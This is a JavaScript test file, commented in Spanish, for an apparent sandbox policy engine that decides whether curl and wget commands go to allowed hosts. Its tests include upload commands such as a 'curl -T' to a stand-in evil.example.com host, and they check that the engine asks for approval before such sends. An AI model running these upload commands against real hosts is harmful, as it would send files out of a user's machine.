// Bloque 5 (red fuera del sandbox): raw.githubusercontent.com entra a la lista base, y
// sólo él. Es de sólo lectura: con la regla de dirección, permitirlo habilita lecturas
// y nada más (un envío hacia él pide aprobación en cualquier modo).
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { analizarAccion, red } from '../../packages/motor/build/motor/index.js';
import { createBaselinePolicy, evaluateAction } from '../../packages/motor/build/policy-engine/index.js';
import { HOSTS_REGISTROS } from '../../packages/sandbox/build/perfiles.js';

const raiz = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'remand-hosts-base-')));
test.after(() => fs.rmSync(raiz, { recursive: true, force: true }));

function decide(comando, modo) {
  const snapshot = modo ? { ...createBaselinePolicy({}), sandbox: { red: { fueraDelSandbox: modo } } } : createBaselinePolicy({});
  return evaluateAction(
    { tool: { name: 'Bash', kind: 'shell' }, action: { cwd: raiz, command: comando } },
    { snapshot, valid: true, source: 'snapshot' },
    { cwd: raiz, homeDir: raiz, platform: 'linux', env: { HOME: raiz } },
    { analyzer: analizarAccion },
  );
}

test('lista base: raw.githubusercontent.com entra; gist.githubusercontent.com y nada que acepte escritura, no', () => {
  assert.ok(red.HOSTS_BASE.includes('raw.githubusercontent.com'));
  assert.deepEqual([...red.HOSTS_SOLO_LECTURA], ['raw.githubusercontent.com']);
  assert.ok(!red.hostPermitido('gist.githubusercontent.com', red.HOSTS_BASE));
  assert.ok(!red.hostPermitido('gist.github.com', red.HOSTS_BASE));
  assert.equal(red.HOSTS_BASE.length, 9);
  // El sandbox usa la misma lista.
  assert.ok(HOSTS_REGISTROS.includes('raw.githubusercontent.com'));
});

test('leer de raw.githubusercontent.com ya no pregunta, en ningún modo', () => {
  for (const modo of [undefined, 'preguntar', 'registrar', 'automatico']) {
    for (const c of ['curl -fsSLO https://raw.githubusercontent.com/nodejs/node/main/README.md', 'wget -qO- https://raw.githubusercontent.com/o/r/main/install.txt']) {
      assert.equal(decide(c, modo).effect, 'allow', `${modo}: ${c}`);
    }
  }
});

test('mandar a raw.githubusercontent.com pide aprobación en cualquier modo (sólo lectura)', () => {
  for (const modo of [undefined, 'preguntar', 'registrar', 'automatico']) {
    for (const c of ['curl -X POST -d x=1 https://raw.githubusercontent.com/o/r/main/x', 'curl -T notas.txt https://raw.githubusercontent.com/o/r/main/x']) {
      const d = decide(c, modo);
      assert.equal(d.effect, 'ask', `${modo}: ${c}`);
      assert.match(d.reason, /for reads only/);
    }
  }
  // Lo indeterminado hacia él tampoco pasa.
  assert.equal(decide('(cd x && curl https://raw.githubusercontent.com/o/r/main/x)').effect, 'ask');
  // Y un gist sigue siendo un host fuera de la lista.
  assert.equal(decide('curl -d x=1 https://gist.githubusercontent.com/u/abc/raw').effect, 'ask');
});

test('el host sale de la URL, no de un archivo con nombre de host; cada URL de la línea se juzga', () => {
  // Antes: `-T registry.npmjs.org` se tomaba como host (permitido) y el destino real no se miraba.
  assert.equal(decide('curl -T registry.npmjs.org https://evil.example.com/').effect, 'ask');
  // Antes: sólo contaba la primera URL.
  assert.equal(decide('curl https://api.github.com/x https://evil.example.com/y').effect, 'ask');
  assert.equal(decide('curl https://api.github.com/x https://raw.githubusercontent.com/o/r/main/y').effect, 'allow');
});
